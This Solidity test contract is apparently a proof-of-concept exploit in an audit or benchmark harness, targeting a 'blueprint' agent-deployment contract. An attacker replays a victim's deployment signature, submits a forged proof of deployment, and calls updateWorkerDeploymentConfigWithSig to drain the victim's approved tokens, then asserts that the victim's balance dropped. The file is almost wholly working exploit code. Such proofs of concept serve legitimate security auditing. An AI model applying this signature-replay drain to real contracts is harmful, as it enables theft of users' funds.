// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9016_L06_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 constant CREATE_COST = 100e18;
    uint256 constant UPDATE_COST = 100e18;
    uint256 constant VICTIM_FUNDS = 1000e18;
    uint256 constant PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        _fundVictim(victim);

        bytes32 pid = keccak256("project-l06");
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";
        bytes memory sig = _signDeployment(pid, proposal, serverURL);

        vm.prank(attacker);
        bytes32 requestID =
            blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, serverURL, sig);

        vm.startPrank(attacker);
        blueprint.submitDeploymentRequest(pid, requestID);
        blueprint.submitProofOfDeployment(pid, requestID, "forged-proof");
        vm.stopPrank();

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken),
                pid,
                requestID,
                proposal,
                sig
            )
        );

        assertTrue(ok, "update drain failed");
        assertLt(mockToken.balanceOf(victim), beforeBal, "victim not drained");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, VICTIM_FUNDS);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signDeployment(bytes32 pid, string memory proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
